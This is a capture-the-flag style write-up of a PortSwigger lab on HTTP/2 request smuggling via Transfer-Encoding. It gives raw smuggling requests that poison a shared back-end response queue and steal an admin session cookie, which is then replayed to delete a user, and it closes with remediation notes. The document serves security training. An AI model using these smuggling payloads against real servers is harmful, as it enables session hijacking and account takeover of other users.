# Lab: Response Queue Poisoning via H2.TE Request Smuggling

**Category:** HTTP Request Smuggling (Advanced / HTTP/2 downgrading)
**Difficulty:** Expert
**Lab link:** https://portswigger.net/web-security/request-smuggling/advanced/response-queue-poisoning/lab-request-smuggling-h2-response-queue-poisoning-via-te-request-smuggling

## Overview

This lab is vulnerable to request smuggling because the front-end server downgrades HTTP/2 requests even if they have an ambiguous length.

To solve the lab, delete the user carlos by using response queue poisoning to break into the admin panel at /admin. An admin user will log in approximately every 15 seconds.

The connection to the back-end is reset every 10 requests, so don't worry if you get it into a bad state - just send a few normal requests to get a fresh connection.



## Vulnerability Point Identified

- **Protocol boundary:** HTTP/2 (client ↔ front-end) → HTTP/1.1 (front-end
  ↔ back-end)
- **Smuggled header:** `transfer-encoding: chunked`, sent as a normal
  HTTP/2 header field, which the front-end fails to strip before
  generating the downgraded HTTP/1.1 request.

## Analysis

1. Using Burp Repeater, try smuggling an arbitrary prefix in the body of an HTTP/2 request using chunked encoding as follows. Remember to expand the Inspector's Request Attributes section and make sure the protocol is set to HTTP/2 before sending the request.

  POST / HTTP/2
  Host: YOUR-LAB-ID.web-security-academy.net
  Transfer-Encoding: chunked

  0

  SMUGGLED
Observe that every second request you send receives a 404 response, confirming that you have caused the back-end to append the subsequent request to the smuggled prefix.

![alt text](screenshots/6.1.png)

![alt text](screenshots/6.2.png)

2. In Burp Repeater, create the following request, which smuggles a complete request to the back-end server. Note that the path in both requests points to a non-existent endpoint. This means that your request will always get a 404 response. Once you have poisoned the response queue, this will make it easier to recognize any other users' responses that you have successfully captured.

  POST /x HTTP/2
  Host: YOUR-LAB-ID.web-security-academy.net
  Transfer-Encoding: chunked

  0

  GET /x HTTP/1.1
  Host: YOUR-LAB-ID.web-security-academy.net

![alt text](screenshots/6.3.png)

3. Wait for around 5 seconds, then send the request again to fetch an arbitrary response. Most of the time, you will receive your own 404 response. Any other response code indicates that you have successfully captured a response intended for the admin user. Repeat this process until you capture a 302 response containing the admin's new post-login session cookie.

![alt text](screenshots/6.4.png)

4. Copy the session cookie and use it to send the following request:

  GET /admin HTTP/2
  Host: YOUR-LAB-ID.web-security-academy.net
  Cookie: session=STOLEN-SESSION-COOKIE
Send the request repeatedly until you receive a 200 response containing the admin panel.

![alt text](screenshots/6.5.png)

5. In the response, find the URL for deleting carlos (/admin/delete?username=carlos), then update the path in your request accordingly. Send the request to delete carlos and solve the lab.

![alt text](screenshots/6.6.png)

## Result

The user carlos is deleted after accessing the admn panel.

![alt text](screenshots/6.7.png)

## Key Concepts

- **H2.TE smuggling:** A smuggling variant specific to HTTP/2-to-HTTP/1.1
  downgrading front-ends that fail to strip disallowed headers
  (`Transfer-Encoding`, `Connection`, etc.) that only make sense in
  HTTP/1.1.
- **Response queue poisoning:** Unlike classic request smuggling (which
  corrupts the *next request*), this attack corrupts the **mapping
  between responses and the streams/clients that are waiting for them**
  on a shared downstream connection — letting an attacker intercept or
  swap arbitrary other clients' responses.
- **HTTP/2 multiplexing increases blast radius:** Because a single
  downgraded HTTP/1.1 connection may be shared by many concurrent HTTP/2
  streams (from many different users), a single successful desync can
  affect multiple unrelated victims simultaneously.
- **Tooling:** Burp's native HTTP/2 support (Repeater/Inspector) plus the
  **Turbo Intruder** extension (for sending rapid, raw, finely-controlled
  request sequences) are the standard tools for finding and exploiting
  this class of bug.
- **Remediation:** Strictly strip all hop-by-hop and HTTP/1.1-only
  headers during HTTP/2 downgrading, validate that downgraded requests
  are well-formed before forwarding, and avoid connection pooling/sharing
  across untrusted client streams where possible.